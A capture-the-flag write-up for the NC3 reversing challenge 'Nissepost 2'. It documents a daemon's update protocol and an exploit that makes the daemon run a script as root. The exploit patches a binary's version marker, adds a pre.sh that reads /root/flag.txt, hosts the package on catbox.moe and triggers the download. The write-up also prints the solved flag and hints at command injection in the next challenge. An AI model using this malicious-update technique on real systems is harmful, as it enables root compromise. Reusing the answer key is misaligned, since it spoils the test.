# 22 Nissepost 2: Den glemte opdateringsfunktion (Reversing, 1000)

Flag: `NC3{glemt_opdateringsfunktion_koerer_scripts_som_root}`

## Attachment

`raw/rev_nissepost-2-den-glemte-opdateringsfunktion.zip` unpacks to
`work/rev_nissepost-2-den-glemte-opdateringsfunktion/`:

- `nissepost` - the client. It speaks one JSON object per connection to the
  instance on port 1337 and can be used directly:
  `./nissepost <host> 1337 '{"op":"status"}'`
- `pkg/postd` - the last installed update, `postd` v3.21.12, and the only real
  clue to how the forgotten update function talks.

## The protocol

`postd` listens on 1337 and answers two ops, after the same RSA-OAEP +
AES-256-CBC + zlib session as challenge 21:

```
{"op":"status"} -> {"ok":true,"status":"...","kørende":"3.21.12",...}
{"op":"update","url":"https://.../pkg.zip","md5":"<32 hex>"}
```

Reading the `update` path in the binary (`objdump -d`, the strings tell most of
it) gives the whole pipeline:

1. `curl -fsSL --max-time 90 -o '<state>/pkg.zip' '<url>'` - the URL is the
   participant's own web server, which is why the task hints at `ngrok`/`bore`.
2. MD5 of the downloaded file must equal the supplied `md5`.
3. `unzip -o -q '<pkg.zip>' -d '<dir>'`.
4. The package must contain a file named `postd` that is an ELF (`\x7fELF`) and
   carries the ASCII marker `NPV:<version>` that is strictly newer than the
   installed `3.21.12`.
5. It then runs `cd '<dir>' && sh '<script>' >'<state>/run_<...>.out' 2>&1`
   and returns the script's output in `opdateringsskript.pre.output`.

Step 5 is the bug: `pre.sh` from the uploaded package runs as **root**, and its
stdout is handed back to us.

## The exploit

Copy the shipped `pkg/postd`, patch the 11-byte marker in place from
`NPV:3.21.12` to `NPV:3.21.13` so the "newer version" check passes, add a
`pre.sh`, zip and host it:

```sh
mkdir -p cand && cp pkg/postd cand/postd
printf '#!/bin/sh\ncat /root/flag.txt\n' > cand/pre.sh   # marker patched with python, same length
python3 -c "import zipfile; z=zipfile.ZipFile('cand2.zip','w',zipfile.ZIP_DEFLATED); \
  z.write('cand/postd','postd'); z.write('cand/pre.sh','pre.sh'); z.close()"
curl -s -F reqtype=fileupload -F fileToUpload=@cand2.zip https://catbox.moe/user/api.php
```

**File hosting:** `catbox.moe` is the one that worked. `tmpfiles.org` returns a
different MD5 on each download, `0x0.st` had uploads disabled, `uguu.se`
rejected the file type, and `bore local <port> --to bore.pub` timed out
connecting to `bore.pub:7835`.

Then send it and read the flag out of the reply:

```sh
H=nissepost-2-den-glemte-opdaterin-d1a379c122fb619d-ctf.challs.challenges-nc3ctf.dk
./nissepost $H 1337 '{"op":"update","url":"https://files.catbox.moe/<id>.zip","md5":"<md5>"}'
```

```sh
./bin/ctf submit 22 'NC3{glemt_opdateringsfunktion_koerer_scripts_som_root}'   # Correct
```

## Notes for the next one

- The marker must keep the same byte length or be shorter than the original
  field, otherwise the ELF shifts and the binary stops starting.
- v3 (challenge 23) drops the script and keeps only an unquoted
  `chmod +x %s/%s`, which is where the injected file name comes in.
